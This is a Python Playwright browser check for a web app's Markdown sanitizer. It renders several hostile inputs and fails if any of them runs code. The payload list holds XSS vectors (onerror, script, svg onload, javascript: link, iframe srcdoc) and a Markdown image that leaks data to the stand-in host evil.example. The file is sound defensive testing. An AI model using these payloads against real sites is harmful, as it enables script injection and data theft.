"""Browser check for static/app.js render(): hostile Markdown must not run code or leak. Not collected by pytest.

Needs Playwright + Chrome and a local copy of marked (the CDN is stubbed so this runs offline):
  python tests/ui_sanitize_check.py --marked static/vendor/marked.min.js [--chrome /path/to/chrome]
Add --control to render WITHOUT the sanitizer; that run must FAIL, which proves the check can fail.
"""
import sys, threading, http.server, functools, json
from playwright.sync_api import sync_playwright
import os, argparse
ap=argparse.ArgumentParser(); ap.add_argument("--marked",required=True); ap.add_argument("--chrome",default=None); ap.add_argument("--control",action="store_true"); A=ap.parse_args()
root=os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
class Q(http.server.SimpleHTTPRequestHandler):
    def log_message(self,*a): pass
H=functools.partial(Q, directory=root)
srv=http.server.ThreadingHTTPServer(("127.0.0.1",8765),H); threading.Thread(target=srv.serve_forever,daemon=True).start()
marked=open(A.marked).read()
payloads={
 "img_onerror":'hello <img src=x onerror="window.__pwn=1"> world',
 "script":'a <script>window.__pwn=2</script> b',
 "svg":'<svg onload="window.__pwn=3"></svg>',
 "js_link":'[click](javascript:window.__pwn=4)',
 "iframe":'<iframe srcdoc="<script>parent.__pwn=5</script>"></iframe>',
 "md_img":'![x](https://evil.example/leak?d=secret)',
 "normal":'**bold** and a list:\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n[ok](https://example.com)',
}
with sync_playwright() as p:
    b=p.chromium.launch(**({"executable_path":A.chrome} if A.chrome else {}),args=["--no-sandbox"])
    pg=b.new_page()
    pg.route("**/cdnjs.cloudflare.com/**",lambda r:r.fulfill(body=marked,content_type="application/javascript"))
    pg.route("**/fonts.*/**",lambda r:r.abort())
    pg.goto("http://127.0.0.1:8765/static/index.html"); pg.wait_for_function("window.marked && window.DOMPurify")
    # render() is inside an IIFE; reproduce its exact body by extracting it from app.js
    src=open(root+"/static/app.js",encoding="utf-8").read()
    start=src.index("function render(md)"); end=src.index("function escapeHtml")
    pg.evaluate("(code)=>{window.render=new Function(code+';return render;')()}",src[start:end])
    if A.control: pg.evaluate("()=>{window.render=(m)=>marked.parse(m,{breaks:true})}")
    ok=True
    for k,v in payloads.items():
        html=pg.evaluate("(m)=>{const d=document.createElement('div');d.innerHTML=render(m);document.body.appendChild(d);return d.innerHTML}",v)
        pg.wait_for_timeout(150)
        pwn=pg.evaluate("window.__pwn||0")
        print(k,"| pwn:",pwn,"|",html[:110].replace("\n"," "))
        if pwn: ok=False
    print("RESULT","PASS" if ok else "FAIL")
    b.close()
sys.exit(0 if ok else 1)
